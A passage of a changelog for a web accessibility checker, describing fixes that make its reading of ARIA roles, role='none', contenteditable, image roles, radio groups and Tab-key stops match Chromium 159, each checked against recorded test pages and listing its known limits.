reading is unchanged; the six other records agree (and 0.5.322's reading gets 1,284 of them wrong);
twelve cases of when the tag decides; an item outside its container falls back to its tag; the
`aria-v21` message now names "paragraph" and "form" (with "even empty" where it is); a label on
`<p role="none">` names "paragraph"; five cases where Chromium hides the element or nothing is asked
get nothing; the real site gets nothing new; `--help` names `aria-v22`. Three tests in
`test_aria_none_names.py` and five in `test_aria_none_undone.py` were changed, honestly: they held
the old gap as expected (`KNOWN_PARAGRAPHS`, a `<p>` said to be only "kept"), and now expect the
role; a new test in the first and the old-reading fixture in the second switch `aria-v22` off and
show 0.5.322's numbers come back. Deliberate
breaks of the fix: **9 of 10 caught** (`p` dropped, `form` dropped, a name required for `form`, the
`none_sticks` check off, the focus/attribute check off, `none` always undone, the item fallback off,
any role word letting the tag decide, `generic` read as the tag). The one not caught: reading the
tag even when a role was already found changes nothing, because where a role is found the tag never
decides (a second lock, not a behaviour).

**The real site** gives the same answer: 12 pass, 17 notes (no `<p>` or `<form>` has
`role="none"` or `"presentation"`).

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked. Other
tags Chromium gives a role axe-core's table doesn't (`<blockquote>`, `<code>`, `<strong>`, `<em>`,
`<time>`, `<del>`, `<ins>`, `<sub>`, `<sup>`, `<caption>`, ...) weren't recorded and are still read
as no role. `<p role="doc-abstract">` is read as no role where Chromium says `doc-abstract` (a `doc-*`
role is dropped by `explicit_role` without `dpub`; it was so before this pass). 0.5.321's six `<td>`
in a `<table role="form none" aria-label>` and 0.5.319's note (a radio's `form` attribute inside a
`<form>`) are unchanged.

### A `role="none"` that Chromium undoes is reported (0.5.322, `aria-v21`)

Tested in software, and every message checked against Chromium's own accessibility tree; no
screen reader. Closes the limit 0.5.321 wrote down: "A blank label (`aria-label=""`) also undoes
`role="none"` in Chromium, silently, and the checker still says nothing about it."

- **Asked the real thing first.** A probe in Chromium 159 (216 pages: eight tags, 27 attributes)
  pinned the rule before any code changed. Every attribute in `_UNDOES_NONE` undoes
  `role="none"`/`"presentation"` even when empty (`aria-label=""`, `aria-labelledby=" "`,
  `aria-describedby=""`, `aria-live=""`, `aria-busy="false"`, ...), and so does focus
  (`tabindex="0"`/`"-1"`, `contenteditable`). `aria-hidden`, `aria-disabled`, `aria-invalid`,
  `aria-haspopup`, `tabindex=""`, `tabindex="x"` and `title=""` don't. A surprise: a `disabled`
  button keeps `role="none"` even with `tabindex="0"` or `contenteditable`, because Chromium
  doesn't focus a disabled control at all.
- **Found (0.5.321)**, with the real checker against the new record: **no message at all** for
  the **297** recorded elements whose `none` Chromium undoes into a role a screen reader announces
  (and no other message covers), and the role of **54** disabled controls wrong (read as focusable,
  so as a button, textbox, checkbox or combobox, where Chromium hides them).
- **Fixed** (`app/aria_check.py`, `aria-v21`, standard library only): new `none_undone_problem`,
  `_control_disabled` and `_tag_focus`; `_focusable` now says no for a disabled control, the way
  `a11y_check._disabled` already did for Tab's stops. The message names what undoes the role and
  the role Chromium reads: `<nav role="none" aria-label="">` gets "role="none" doesn't hide this
  <nav>: aria-label (even empty) undoes role="none" in Chromium, so it reads it as "navigation";
  remove aria-label so role="none" hides it as meant, or drop role="none" to keep its role
  "navigation"". A tag that takes focus itself (`<button role="none">`, a link with `href`) is told
  Chromium never hides what takes focus, and to drop the role. No message where Chromium reads the
  element as `generic` (a `<div>` or `<span>`: nothing is announced), beside `aria-v20`'s label
  message or `aria-v17`'s list message, or where the `none` sticks.

**Checked against Chromium:** new `tests/make_none_undone_chromium.py` writes 320 pages (20 by
hand, 300 from a fixed seed), each holding one to three targets: one of 26 tags (some `disabled`
or inside a `<fieldset disabled>`, with and without a `<legend>`), a role (12 shapes) and zero to
two attributes from the 18 that undo `none` (empty, blank or filled), 13 that don't, six focus
shapes or `disabled`. It records Chromium's role, name and parent for 1,000 elements in about 3
seconds; twice gave the same file byte for byte (`tests/none_undone_chromium.json`). Of 626
elements with `role="none"`/`"presentation"`, the new message appears on exactly the **297**
Chromium says should have one and names Chromium's role every time; the only misses are **15**
`<p>` elements (below). A second run of 600 new pages (another seed, not kept, so the fix wasn't
only tuned to the kept file) gave **527** right messages; its **18** misses are all `<p>` too.

**Proof:** `tests/test_aria_none_undone.py`, 39 tests: the record is whole, from Chromium 159, and
its pages are the generator's pages; the parser builds Chromium's page; Chromium's own answers on
the hand pages show the rule; the record holds enough; roles match Chromium except the 15 known
paragraphs; a disabled control keeps `none` (unless an attribute Chromium counts undoes it);
`_control_disabled` agrees with `a11y_check._disabled` on every element; 0.5.321's reading gets 54
disabled controls wrong and said nothing for 297 elements; the message appears exactly where
Chromium undoes `none`; it names Chromium's role; it names only attributes that are there and that
Chromium counts; one per element; seven hand cases name what undoes it; three focusable tags are
told to drop the role; ten cases where `none` holds or nothing is announced get nothing; a
legend's control isn't disabled; the label and list messages are left alone; the real site gets
nothing new; `--help` names `aria-v21`. Deliberate breaks of the fix: **12 of 13 caught**
(disabled ignored, the fieldset ignored, the legend exception off, disabled read after `tabindex`,
"even empty" never said, a focusable tag treated like the rest, the list message doubled, `generic`
reported, `tabindex` not named, `contenteditable` not named, the message beside a label message,
the rule off). The one not caught: dropping the caller's `none_sticks` guard changes nothing,
because `chromium_role` already gives no role where the `none` sticks, so the guard is a second lock.

**The real site** gives the same answer: 12 pass, 17 notes (no page uses `role="none"` or
`"presentation"`).

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked. A
focusable `<div role="none" tabindex="0">` is read as `generic` and gets no message, though a
keyboard stops on something with no role there (a different rule). The `<p>` gap 0.5.321 wrote down
is unchanged: `chromium_role` reads it as no role where Chromium says `paragraph`, so
`<p role="none" aria-describedby>` gets no message (15 elements on the record, 18 on the fresh run).

### A label on `role="none"` is read the way Chromium reads it (0.5.321, `aria-v20`)

Tested in software, and every message checked against Chromium's own accessibility tree; no
screen reader. Closes the limit 0.5.316 wrote down: "When a name undoes the `none`, the same list
still gets the prohibited-attribute message "role="none" may not have aria-label (screen readers
ignore it there)", which Chromium contradicts."

- **Asked the real thing first.** A probe in Chromium 159 (about 90 pages: twelve tags, seven
  label shapes) pinned the rule before any code changed. Any `aria-label` or `aria-labelledby`
  attribute (even empty, only spaces, or naming an id that isn't on the page) undoes
  `role="none"`/`"presentation"`: the element keeps its own role (`<ul>` a list, `<nav>`
  navigation, `<h2>` a heading, `<div>` generic, `<form>` a form). A label with text (or naming an
  id that is there) becomes the name, so it is used, not ignored. A `<section>` comes back as a
  region only when the label really names it. The one place the label is ignored: a `none`
  Chromium reached by passing over an unnamed `region` or `form` (`role="region none"`).
- **Found (0.5.320)**, with the real checker against the new record: **259 of 263** elements that
  got the prohibited-label message were told "(screen readers ignore it there)" while Chromium
  kept them and (mostly) read the label as their name. Only 4 were really ignored.
- **Fixed** (`app/aria_check.py`, `aria-v20`, standard library only): new `none_name_problem` and
  `_name_said`. For `role="none"`/`"presentation"` the message now says what Chromium does:
  `<nav role="none" aria-label="Lbl">` gets "role="none" may not have aria-label, and Chromium
  doesn't ignore it there: a label attribute undoes role="none", so Chromium reads this <nav> as
  "navigation" and names it "Lbl"; remove aria-label so role="none" hides it as meant, or drop
  role="none" to keep its role "navigation"". A tag with no role to go back to (`<div>`, `<span>`,
  `<p>`) is "kept in its accessibility tree instead of hiding it". `aria-labelledby` naming an id
  that is there wins over `aria-label`, as in Chromium. Both attributes make one message, not two.
  A list `aria-v17` already reports (same attribute, same fix) gets no second message. A label of
  Unicode spaces only (a no-break space) counts, as in Chromium, and the message says so. The old
  words stay where Chromium really ignores the label (`none_sticks`), and for other roles' prohibited
  attributes (not recorded here).

**Checked against Chromium:** new `tests/make_none_names_chromium.py` writes 320 pages (20 by
hand, 300 from a fixed seed), each holding one to three targets: one of 20 tags, a role (11
shapes: `none`, `presentation`, capitals, spaces, `foo none`, `region none`, `form none`, `none
region`), a label (17 shapes) and sometimes focus, `aria-describedby` or `aria-roledescription`.
It records Chromium's role, name and parent for 1,028 elements in about 3 seconds; twice gave the
same file byte for byte (`tests/none_names_chromium.json`). Every one of the checker's **278**
label messages on it agrees with Chromium's role and name (4 "ignored", 202 naming a role, 72
"kept in the tree"). A second run of 600 new pages (another seed,
not kept, so the fix wasn't only tuned to the kept file) gave **540** label messages, all agreeing.

**Proof:** `tests/test_aria_none_names.py`, 32 tests: the record is whole, from Chromium 159, and
its pages are the generator's pages; the parser builds Chromium's page; Chromium's own answers on
the hand pages show the rule; every label message agrees with Chromium's role and name; one message
per element; the split of messages; 0.5.320's reading said "ignored" for 259 elements Chromium kept;
the 17 elements that lost their label message are lists whose `aria-v17` message says it; eight
tags name the role Chromium keeps; `<div>`, `<span>` and `<p>` are "kept in the tree"; the message
keeps "may not have aria-label" and the fix; `presentation` is named as written; both attributes
make one message named from `aria-labelledby`; a missing id names nothing; one present id names; a
`<section>` without a real name is no region; a no-break space is a name; a sticking `none` keeps
the old words; a blank label still gets no label message; the 0.5.316 list gets only the list
message; other roles keep their message; `--help` names `aria-v20`. Deliberate breaks of the fix:
**11 of 11 caught** (the sticking-`none` check dropped, the rule off, the list de-duplication off,
the role never named, a missing id counted as a name, `aria-label` winning over `aria-labelledby`,
Unicode spaces stripped, the name never said, only the first of two attributes named, the old
words kept, `--help` without `aria-v20`).

**The real site** gives the same answer: 12 pass, 17 notes (no page puts a label on `role="none"`).

**Found, not fixed (written down):** in the same record, `chromium_role` reads a plain `<p>` as no
role where Chromium says `paragraph` (28 elements) and a `<form>` with no name as no role where
Chromium says `form` (16; Chromium 159 keeps every `<form>` a form, named or not). Six `<td>` inside
a `<table role="form none" aria-label>` (which Chromium turns into a named form) are still read as
cells; Chromium makes them generic. None of these changes a message here, but they touch many rules,
so they wait for their own pass.

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked. A
blank label (`aria-label=""` or only ASCII spaces) undoes `role="none"` in Chromium too, silently;
the checker still says nothing about it (ARIA's prohibition is about a label with text). Other
roles with prohibited labels (`role="code" aria-label`) keep their old message and weren't recorded.

### An `<img alt="">` is kept an image where Chromium keeps it (0.5.320, `aria-v19`)

Tested in software, and every answer checked against Chromium's own accessibility tree; no screen
reader. Closes the note 0.5.317 wrote down as found, not fixed: "Chromium reads `<img alt=""
title="t">` as an image; the checker (axe-core's rule) calls it decoration."

- **Asked the real thing first.** Two small probes in Chromium 159 (about 45 pages) pinned the
  rule before any code changed. An `<img alt="">` stays an image when its `title` has anything in
  it (one space, a tab or a newline is enough; `title=""` isn't), or when it has an `onclick`,
  `onmousedown` or `onmouseup` attribute, even an empty one (`ondblclick`, `onkeydown`,
  `onmouseover` and `onpointerdown` don't count). Neither undoes an explicit
  `role="none"`/`"presentation"`. An `alt` of spaces only is already a name, so that one was right.
- **Found (0.5.319)**, with the real checker against the new record: the role of **124 of 621**
  recorded images was wrong (every one an image taken to be decoration), and the checker's
  messages were wrong on **33 of 320** pages. `<div role="list"><img alt="" title="Logo"></div>`
  got "holds no "listitem", so a screen reader announces it empty", though a screen reader finds an
  image there; a menu holding `<img alt="" onclick="go()">` next to its items got no message at
  all.
- **Fixed** (`app/aria_check.py`, `aria-v19`, standard library only): new `_img_kept` (a non-empty
  `title`, or one of `_CLICK_ATTRS`), which `implicit_role` now asks alongside ARIA, focus and the
  image's own `contenteditable`. Everything that reads an element's role follows (the
  required-children and attribute checks, `chromium_role`).

**Checked against Chromium:** new `tests/make_img_roles_chromium.py` writes 320 pages (20 by hand,
300 from a fixed seed): no wrapper or one (`<div>`, `<div role="list">`, `<div role="menu">`, `<a
href>`, `<div contenteditable>`, `<ul>`) around one to three images, each with an `alt` (none,
empty, a space, a word), a `title` (8 shapes), an event attribute (14 shapes) and sometimes an ARIA
attribute, a `tabindex` or a `role`. It records Chromium's role and the parent for 1,153 elements
in about 3 seconds; twice gave the same file byte for byte (`tests/img_roles_chromium.json`). The
checker now matches Chromium's role on **all 621** images. A second run of 600 new pages (another
seed, not kept, so the fix wasn't only tuned to the kept file) matched on **all 1,193** images.

**Proof:** `tests/test_aria_img_roles.py`, 44 tests: the record is whole, from Chromium 159, and
its pages are the generator's pages; the parser builds Chromium's page; Chromium's own answers on
the hand pages show the rule; the role matches on every recorded image; 0.5.319's reading got 124
wrong and changed the messages on 33 pages; six titles keep the image and three don't; six click
handlers keep it and five other handlers don't; `role="none"`/`"presentation"` still wins over a
title and a click handler; ARIA, focus and `contenteditable` still keep it; a plain `alt=""` is
still decoration; a titled image inside an editable parent stays an image; a list or menu holding
such an image is told so (0.5.319 called the list empty and said nothing about the menu); the
attribute check reads a titled image as an image; `--help` names `aria-v19`. Deliberate breaks of
the fix: **10 of 10 caught** (title trimmed, `title=""` counted, title ignored, `onmouseup`
dropped, `onpointerdown` counted, `onclick` dropped, an empty `onclick` ignored, the rule off, a
title undoing `role="none"`, `--help` without `aria-v19`).

**The real site** gives the same answer: 12 pass, 17 notes (no image there has a `title` or a
click handler).

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked. A
click handler added from a script (`addEventListener("click", ...)`) keeps the image in Chromium
too, but can't be seen in the HTML, so the checker doesn't know about it. `<img usemap>` and
`<img ismap>` weren't modelled (both stayed out of Chromium's tree with `alt=""` in the probe, as
the checker already reads them).

### A group of radio buttons is one Tab stop, as in Chromium (0.5.319, `radio-groups-v1`)

Tested in software, and every answer checked against what Tab, Shift+Tab and the arrow keys really
did in Chromium 159; no screen reader. Closes the limit 0.5.318 wrote down: "Radio groups aren't
modelled (every radio counts as a stop; Chromium stops on one per group)".

- **Asked the real thing first.** A probe of about 30 pages pinned the rules before any code
  changed. Radios with the same non-empty `name` (letter case and spaces count) and the same form
  owner are one group. Tab lands on one radio per group: the checked one when Tab could land on
  it, else the first one Tab reaches (Shift+Tab: the last), even with other stops in between. A
  disabled, hidden or `tabindex="-1"` checked radio leaves the group as if nothing were checked.
  From the group's stop the arrow keys go round every radio of the group that isn't disabled or
  hidden, `tabindex="-1"` and `aria-hidden` ones included. Radios with no name are separate Tab
  stops but, surprisingly, one ring for the arrow keys.
- **Found (0.5.318)**, with the real checker against the new record: `tab_order` was wrong on
  **111 of 320** pages, with **144** extra stops (every one a radio Tab skips; the rest of the
  order stood). The `aria-hidden` check passed `<div aria-hidden="true"><input type="radio"
  tabindex="-1">` next to a radio of the same group, though the arrow keys land on it; the
  record holds **168** radios only the arrow keys reach, **24** with `tabindex="-1"` and **26**
  inside `aria-hidden`.
- **Fixed** (`app/a11y_check.py`, standard library only): new `form_owner`, `radio_group`,
  `radio_groups` and `checked_radio`; `tab_order` keeps one radio per group and takes `back=True`
  for Shift+Tab's order; new `keyboard_stop` (a Tab stop, or a radio the arrow keys reach from its
  group's stop), which the `aria-hidden` and scroll-box checks now ask.

**Checked against Chromium:** new `tests/make_radio_groups_chromium.py` writes 320 pages (20 by
hand, 300 from a fixed seed): three to seven parts (radios with a few names, buttons, checkboxes
sharing a group's name, and wrappers: `<form>`, `hidden`, `inert`, `aria-hidden`, `<fieldset
disabled>`, closed or open `<details>`, `<template>`), radios sometimes `checked`, `disabled`,
`hidden`, `inert`, with a `tabindex`, a `form` attribute or `type` written another way. Each page
gets a fresh tab for Tab, another for Shift+Tab, and one per radio Tab landed on for `ArrowDown`
(an arrow key checks the radio it lands on); about 90 seconds, and twice the same file byte for
byte (`tests/radio_groups_chromium.json`: 3,654 elements, 1,266 Tab stops, 699 arrow walks). The
checker now matches Tab's order, Shift+Tab's order and every element a keyboard reached **on all
320 pages**. A second run of 620 new pages (another seed, not kept) matched all three on **all
620**.

**Proof:** `tests/test_a11y_radio_groups.py`, 54 tests: the record is whole and from Chromium 159;
the parser builds Chromium's page; Tab's and Shift+Tab's order on all 320 pages; each
hand-written page by name; 0.5.318's reading got 111 pages wrong and only ever added radios;
the checked radios match Chromium's on every page but one (below); `keyboard_stop` names exactly
the elements a keyboard reached; unnamed radios; 12 one-stop-per-group cases; form owners;
`aria-hidden` now fails around a radio the arrow keys reach (also with no name) and passes when
no key reaches it (no stop to start from, disabled, another group, another form); the skip-link
check; scroll boxes; the real site still passes. Deliberate breaks of the fix: **17 of 17
caught**.

**The real site** has no radio buttons, so the answer is the same: 12 pass, 17 notes.

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked. A
checked radio whose `form` attribute is written inside a `<form>` is grouped with that form while
the page is written, so it unchecks that form's checked radio too (1 page of 320 here, 2 of 620
in the second run); the checker doesn't read that, and only which radio is checked is wrong
there. A `form` attribute naming a form written later, and radios inside editable content,
weren't recorded.

### The Tab key's stops are read the way Chromium reads them (0.5.318, `tab-stops-v1`)

Tested in software, and every answer checked against what the Tab key really did in Chromium 159;
no screen reader. Closes the limit 0.5.317 wrote down: "`a11y_check`'s own `_focusable` (focus
inside `aria-hidden`, the skip-link and scroll-box rules) still doesn't know `contenteditable` at
all".

- **Found (0.5.317)**, with the real checker against a new Chromium 159 record: the reading the
  skip-link, `aria-hidden` and scroll-box checks used got **402 of 1,372** recorded elements wrong,
  on **231 of 318** pages. It missed editing hosts (`<div contenteditable>`), `<summary>`,
  `<iframe>`, `<audio controls>`, `<video controls>` and `tabindex="0abc"`, `"1.5"` or `"-0"`
  (HTML reads all three as numbers); it counted disabled buttons and fields (also inside a
  `<fieldset disabled>`), links inside `hidden`, `inert`, `<template>` or a closed `<details>`,
  `<input type="hidden" tabindex="0">` and `<audio>` without controls. So `<div aria-hidden="true">
  <div contenteditable>` passed (a keyboard user lands in text a screen reader can't read), and
  `<div aria-hidden="true"><button disabled>` failed though Tab never gets there.
  `aria_check._focusable` read `tabindex` with its own pattern: **11 of 155** plain elements wrong.
- **Fixed** (`app/a11y_check.py`, `app/aria_check.py`, standard library only): `html_int` reads
  `tabindex` with HTML's rules for integers (spaces, then `+`/`-`, then digits, the rest ignored);
  `tab_stop` says whether Tab lands on an element (the default stops above; disabled controls,
  hidden inputs, `hidden`, `inert`, `<template>`, `<noscript>` and closed `<details>` out; a
  `<details>` with a negative `tabindex` takes its inside out; an `<area>` only through an image
  that uses its map; in editable content a link and a positive `tabindex` are dropped); `tab_order`
  gives the order (positive `tabindex` first, each `<details>` visited as one group, summary first,
  the way Chromium's shadow tree makes it). The skip-link check now takes the first stop in that
  order, the `aria-hidden` and scroll-box checks ask `tab_stop`, and the `tabindex` check reads
  `"1.5"` as 1. `aria_check._focusable` uses `html_int`.

**Checked against Chromium:** new `tests/make_tab_stops_chromium.py` writes 318 pages (18 by
hand, 300 from a fixed seed): zero to two wrappers (`hidden`, `inert`, `aria-hidden`, editable,
`<fieldset disabled>` with or without a legend, closed or open `<details>`, `<template>`) around one
to four of 27 kinds of target with 16 `tabindex` values (or none) and sometimes `disabled`, `hidden` or
`inert`. Each page gets a fresh tab; Tab is pressed until it leaves the page, and `focus()` is
tried on every element; about 8 seconds, and twice the same file byte for byte
(`tests/tab_stops_chromium.json`, 1,284 elements, 370 stops). The checker now gives Chromium's
stops **in Chromium's order on all 318 pages**. A second run of 600 new pages (another seed, not
kept) matched on **598**; the 2 others put a positive `tabindex` inside editable content, where
Chromium hands focus to the editable box and then skips stops before it. A page like that already
fails the `tabindex` check.

**Proof:** `tests/test_a11y_tab_stops.py`, 74 tests: the record is whole and from Chromium 159; the
parser builds Chromium's page; order and every element's answer match on all 318 pages; each
hand-written page by name; 0.5.317's reading got 402 wrong on 231 pages; `aria_check._focusable`
matches `focus()` on all 155 plain elements (the old pattern got 11 wrong); 21 `html_int` cases;
`aria-hidden` now fails around an editing host, `tabindex="0abc"`, a summary, a details without
one, a frame and media controls, and no longer fails around disabled controls, `hidden`, `inert`,
`<template>`, a hidden input or silent audio, inside a closed `<details>`, or around a link being
edited; `tabindex="-0"` is a stop; the skip-link check sees an editable box or a positive
`tabindex` first and skips disabled or hidden things; scroll boxes with a summary, an editable
box or `tabindex="0abc"` inside pass, and with only a disabled button, a hidden link or a closed
details' inside fail; the real site still passes. Deliberate breaks of the fix: **19 of 19
caught**.

**The real site** gives the same answer: 12 pass, 17 notes.

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked.
Radio groups weren't modelled here (every radio counted as a stop; Chromium stops on one per
group); 0.5.319 reads them, see the next section up. CSS (`display:none`, `visibility:hidden`, `content-visibility`) isn't read for this, so a link a
stylesheet hides still counts; scroll boxes Chromium 159 makes focusable by itself are left to
`scroll-keys-v1`'s own rule; shadow DOM other than `<details>`' is out. The skip-link check still
passes over an `aria-hidden` stop, because the `aria-hidden` check already fails that page.

### `contenteditable` is read the way Chromium reads it (0.5.317, `aria-v18`)

Tested in software, and every finding checked against Chromium's own accessibility tree and
focus; no screen reader. Closes the bug 0.5.316 wrote down as found, not fixed: "`_focusable`
reads a bare or empty `contenteditable` (which HTML treats as "true") as not focusable".

- **Found (0.5.316)**, with the real checker against a new Chromium 159 record: `_focusable` got
  **203 of 1,269** recorded elements wrong and the role of **85 of 780** targets. Two causes. A
  bare or empty `contenteditable` was read as off (`_attr(...) or "x"` turned `""` into `"x"`), so
  `<nav role="none" contenteditable>` (Chromium: `navigation`), `<ul role="none" contenteditable>`
  (a list with nothing in it, which `aria-v17` should report) and `<img alt="" contenteditable>`
  (an image) were taken to be hidden, and `<div role="separator" contenteditable>` (focusable, so
  it needs `aria-valuenow`) passed. And only the element's own attribute was read, so an element
  inside an editable parent counted as focusable, which Chromium doesn't do.
- **Fixed** (`app/aria_check.py`, `aria-v18`, standard library only): new `_editable_own`,
  `_editable` and `_editing_host`. An element is focusable through `contenteditable` only when it
  is an editing host: its own attribute is bare, empty, `true` or `plaintext-only` (any letter
  case; `" true"`, `"yes"`, `"inherit"`, `"1"` and `"false"` aren't) and its parent isn't editable
  (the nearest `contenteditable` that says yes or no, going up, says no). An `<img alt="">` whose
  own attribute turns editing on stays an image even inside an editable parent, where it isn't
  focusable (recorded). Everything that asks `_focusable` (the `role="none"` undo, `_undoers`,
  the separator rule, the range check, the wrapper count) follows.

**Checked against Chromium:** new `tests/make_contenteditable_chromium.py` writes 316 pages (16
by hand, 300 from a fixed seed): zero to three `<div>`/`<span>` wrappers with a `contenteditable`
value or none, around one to four targets (`<nav role="none">`, `<ul role="none">`, `<h2
role="presentation">`, `<img alt="">`, `<div role="separator">`) with 18 different values and
sometimes a `tabindex`. It records, for 1,269 elements, Chromium's role, whether `focus()` took
and the parent, in about 5 seconds; twice gave the same file byte for byte
(`tests/contenteditable_chromium.json`). The checker now matches Chromium's focus on **all 1,269**
and its role on **all 780** targets; 0.5.316's reading (kept in the test) got 203 and 85 wrong.

**Proof:** `tests/test_aria_contenteditable.py`, 45 tests: the record is whole, from Chromium 159,
and its pages are the generator's pages; the parser builds Chromium's page; focus and role match
on every recorded element; 0.5.316's reading got 203 and 85 wrong; seven values turn editing on
and nine don't; an editable parent (seven shapes) takes focus away and four other parents don't;
`tabindex` still counts inside an editable parent; `<body contenteditable>` counts as a parent;
`role="none"` undone by a bare attribute and kept inside an editable parent; `_undoers` names it;
`aria-v17`'s empty-list message now reaches `<ul role="none" contenteditable>` (0.5.316 said
nothing); a focusable separator needs its value; the image rule; `--help` names `aria-v18`.
Deliberate breaks of the fix: **10 of 10 caught** (bare read as off, the parent ignored, spaces
trimmed, letter case kept, `false` read as "ask the parent", only the parent looked at, the image
rule dropped, `plaintext-only` dropped, an unknown value read as off, `--help` without
`aria-v18`).

**The real site** gives the same answer: 12 pass, 17 notes (no page uses `contenteditable`).

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked.
`designMode`, CSS `-webkit-user-modify`, `inert`, hidden and disabled elements weren't probed.
`a11y_check`'s own `_focusable` (focus inside `aria-hidden`, the skip-link and scroll-box rules)
still doesn't know `contenteditable` at all; left for its own pass. Found, not fixed: Chromium
reads `<img alt="" title="t">` as an image, while the checker (axe-core's rule) calls it
presentation; recorded in the probe, not yet in a file. The prohibited-attribute message on a
name that undoes `role="none"` (0.5.316's limit) is unchanged.

### A `role="none"` list that focus or a name undoes is reported empty (0.5.316, `aria-v17`)

Tested in software, and every finding checked against Chromium's own accessibility tree (the
two records earlier sessions made); no screen reader. Closes the limit 0.5.315 wrote down: "A
list whose `role="none"` focus or a name undoes is a list to Chromium whose `<li>` are dropped,
so a screen reader may announce it empty; neither this rule nor `aria-v16` says so".

- **Found (0.5.315)**, with the real checker: `<ul role="none" tabindex="0"><li>a</li></ul>`,
  `<menu role="none" tabindex="0">` and `<ol role="presentation" aria-label="n">` with `<li>`
  inside got **no message about it** (the `aria-label` one got only "may not have aria-label"),
  though Chromium 159 reads each as a list (the `tabindex` or name undoes `role="none"`) and
  ignores every `<li>` in it (`aria-v16`), so a screen reader hears a list with nothing in it.
- **Fixed** (`app/aria_check.py`, `aria-v17`, standard library only): `dropped_items_problem`
  now also covers a `<ul>`, `<ol>` or `<menu>` whose `role="none"`/`"presentation"` focus or a
  global attribute undoes (`_conflict`), when Chromium reads it as a list again
  (`chromium_role`). New `_undoers` names what undoes it. The message: "role="none" is undone by
  tabindex, so Chromium reads this <ul> as a list again but still drops the list-item role of the
  2 <li>, and a screen reader announces a list with nothing in it; remove tabindex so role="none"
  hides the list as meant, or drop role="none" to keep a real list". A list whose `role="none"`
  holds still gets nothing (its items are meant to go), and neither does `role="region none"`
  with focus (`aria-v10`: focus can't undo that `none`).

**Checked against Chromium:** no new recording was needed. The two records
(`tests/list_item_roles_chromium.json`, 0.5.314, and `tests/list_rule_chromium.json`, 0.5.315)
hold **86** `<ul>`, `<ol>` and `<menu>` whose role is `none` or `presentation`. The test works
out from **Chromium's recorded roles alone** which of them are lists with an `<li>` Chromium
ignores: **18**, from both records. The checker now names exactly those 18 and none of the other
68; 0.5.315's rule (kept in the test) named none of the 18.

**Proof:** `tests/test_aria_undone_none_lists.py`, 29 tests: the record holds 86 such lists and
18 empty ones; the message matches the answer key on all 86; 0.5.315's rule missed all 18 and
raised no false alarm; Chromium reads all 18 as lists; seven pages (`tabindex` 0 and -1,
`aria-label`, `aria-describedby`, `aria-labelledby`, `<ol>`, `<menu>`) get it, naming what
undoes the role; several undoers named focus first; only `<li>` a screen reader hears are
counted; ten pages get nothing (`role="none"` that holds, `tabindex="x"`, an `<li>` with its own
role, hidden `<li>`, an empty list, a `<p>`, a `<div>`, `role="region none"`); it is said once and
not with `aria-v16`'s or the "announces it empty" words; `aria-v16`'s message unchanged;
`_undoers`; `--help` names `aria-v17`. One comment in `tests/test_aria_list_item_roles.py`
corrected. Deliberate breaks of the fix: **9 of 9 caught** (the rule off, the Chromium-list
check dropped, the undo check dropped, focus not named, global attributes not named, `title`
counted as an undoer, the old wording used, hidden `<li>` counted, `--help` without `aria-v17`).

**The real site** gives the same answer: 12 pass, 17 notes (it has no list with a role).

**Not checked (honest limits):** no screen reader was run; Firefox and Safari weren't asked. The
same list still gets the prohibited-attribute check's "role="none" may not have aria-label (screen readers ignore it
there)" when a name undoes it, which Chromium contradicts (the name is what brings the list
back); left for a later pass. Found, not fixed: `_focusable` reads a bare or empty
`contenteditable` (which HTML treats as "true") as not focusable, because `_attr(...) or "x"`
turns `""` into `"x"` before the comparison; it touches other rules and isn't recorded in
Chromium yet. `aria-owns` and `<dt>`/`<dd>` are still out.

### The site checker's own list rule reads roles the way Chromium does (0.5.315, `list-v2`)

Tested in software, and every finding checked against Chromium's own accessibility tree; no
screen reader. Closes the limit 0.5.314 wrote down: "`a11y_check`'s own list rule (which
lowercases the role) is unchanged". That rule (part of `name-role-v1`, 0.5.282) is the one that
notes the homepage carousel; it lowercased a role attribute and compared it with `list` as one
word, the way axe-core reads it, while `aria_check` had moved on to Chromium's reading.

- **Found (0.5.314)**, with the real checker on small pages, each compared with Chromium 159:
  `<div role=" list"><li>`, `"list "`, `"list foo"`, `"foo list"`, `"directory"` and
  `"DIRECTORY"` failed with "isn't inside a `<ul>`, `<ol>` or `<menu>`", and `<ul><li role="foo">`,
  `"listitem foo"`, `"foo listitem"`, `role="none" tabindex="0"` and `role="presentation"
  aria-label="n"` failed with "is no longer a list item", though Chromium reads every one of those
  `<li>` as a list item in a list. A `<ul role="directory">` holding a `<div>`, and an `<ol>` or
  `<menu>` whose `role="none"` focus or a name undoes, passed while holding a `<p>` or `<span>`,
  though Chromium reads each as a list.
- **Fixed** (`app/a11y_check.py`, `list-v2`, standard library only): new `list_problems` reads
  every role through new `aria_check.chromium_role` (the reading `aria-v8` to `aria-v16` use,
  `directory` read as `list`). A `<ul>`, `<ol>` or `<menu>` Chromium calls a list may hold only
  `<li>`, `<script>` and `<template>`; an `<li>` right inside it must stay a list item to Chromium,
  except where the list's own role attribute drops it (`aria-v16` already names that list once, so
  no message per `<li>` is added); an `<li>` Chromium calls a list item must sit in a list tag or an
  element Chromium calls a list. The messages' words are unchanged.

**Checked against Chromium:** new `tests/make_list_rule_chromium.py` writes 327 pages (27 by
hand, 300 from a fixed seed: one to three containers of 8 tags with one of 25 role attributes (or
none) and sometimes focus or a name, each holding one to three children: an `<li>` with one of 20
roles or none and one of 5 attributes, an `<li>` in a `<div>`, or one of 8 other tags) and records
2,351 elements in Chromium 159 in about 4 seconds; twice gave the same file byte for byte
(`tests/list_rule_chromium.json`). The test works out what the rule should say from **Chromium's
recorded roles alone** (not from this checker): 286 stray `<li>`, 101 lists holding something
else, 44 `<li>` that lost their role. The rule now says exactly that on **every one of the 327
pages, and on all 325 pages of 0.5.314's record**. 0.5.314's rule was wrong on **196 of 327**
(109 false failures, 170 false passes) and on 89 of 0.5.314's 325.

**Proof:** `tests/test_a11y_list_rule.py`, 37 tests: the record is what the maker writes,
answered in full, parsed the same; `chromium_role` gives every recorded list, list item and
wrapper Chromium's role; the rule matches the expected findings on both records, 0.5.314's rule
(kept in the test) wrong on 196 and 89 pages; the 11 false failures and 3 false passes above;
8 cases that were right before staying right; a list whose role drops its items named once, by
